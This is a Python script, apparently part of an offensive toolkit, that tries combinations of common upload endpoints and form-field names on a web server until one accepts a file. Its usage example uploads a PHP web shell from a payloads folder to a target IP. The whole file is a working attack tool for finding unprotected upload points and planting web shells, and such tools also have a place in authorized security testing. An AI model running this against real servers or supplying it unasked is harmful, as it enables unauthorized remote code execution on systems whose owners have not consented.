#!/usr/bin/env python3
"""
Simple File Upload Tool - Auto-detects correct endpoint and parameters
"""

import requests
import sys
from pathlib import Path

def test_upload(base_url, file_path, endpoint, param_name):
    """Test a single upload configuration"""
    url = f"{base_url.rstrip('/')}/{endpoint.lstrip('/')}"
    
    try:
        with open(file_path, 'rb') as f:
            files = {param_name: (Path(file_path).name, f, 'application/octet-stream')}
            
            print(f"\n[*] Testing: {url}")
            print(f"    Parameter: {param_name}")
            print(f"    File: {Path(file_path).name}")
            
            response = requests.post(url, files=files, timeout=10)
            
            print(f"    Status: {response.status_code}")
            
            if response.status_code == 200:
                print(f"    ✓ SUCCESS! Upload accepted")
                print(f"    Response: {response.text[:200]}")
                return True
            elif response.status_code == 500:
                print(f"    ✗ Server Error (500) - Wrong endpoint/parameter")
            elif response.status_code == 404:
                print(f"    ✗ Not Found (404) - Wrong URL")
            else:
                print(f"    Response: {response.text[:200]}")
                
    except requests.exceptions.RequestException as e:
        print(f"    ✗ Connection Error: {e}")
    except Exception as e:
        print(f"    ✗ Error: {e}")
    
    return False

def auto_detect(base_url, file_path):
    """Auto-detect the correct upload configuration"""
    
    print("="*60)
    print("  AUTO-DETECTING UPLOAD CONFIGURATION")
    print("="*60)
    
    # Common endpoints to test
    endpoints = [
        'upload.php',
        'upload/',
        'upload/index.php',
        'files/upload.php',
        'admin/upload.php',
        'fileupload.php',
        'uploader.php',
        'upload/upload.php',
    ]
    
    # Common parameter names
    params = [
        'file',
        'upload',
        'userfile',
        'uploadedfile',
        'fileToUpload',
        'image',
        'photo',
        'attachment',
    ]
    
    print(f"\nTesting {len(endpoints)} endpoints x {len(params)} parameters = {len(endpoints)*len(params)} combinations...")
    print("This will take about 30 seconds...\n")
    
    for endpoint in endpoints:
        for param in params:
            if test_upload(base_url, file_path, endpoint, param):
                print("\n" + "="*60)
                print("  ✓✓✓ WORKING CONFIGURATION FOUND! ✓✓✓")
                print("="*60)
                print(f"\nUse this command:")
                print(f"python tests\\upload_tests.py -u {base_url}/{endpoint} -f {file_path} --param {param}")
                print("\n" + "="*60)
                return True
    
    print("\n" + "="*60)
    print("  ✗ NO WORKING CONFIGURATION FOUND")
    print("="*60)
    print("\nPossible issues:")
    print("  1. Server requires authentication (cookies/headers)")
    print("  2. Server requires additional form fields")
    print("  3. CSRF token required")
    print("  4. Different HTTP method needed (PUT/PATCH)")
    print("\nTry manual upload via browser to see what's required.")
    return False

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("\nUsage:")
        print("  python simple_uploader.py <base_url> <file_path>")
        print("\nExample:")
        print("  python simple_uploader.py http://192.168.0.1 payloads\\webshells\\php\\simple_shell.php")
        sys.exit(1)
    
    base_url = sys.argv[1]
    file_path = sys.argv[2]
    
    if not Path(file_path).exists():
        print(f"Error: File not found: {file_path}")
        sys.exit(1)
    
    auto_detect(base_url, file_path)
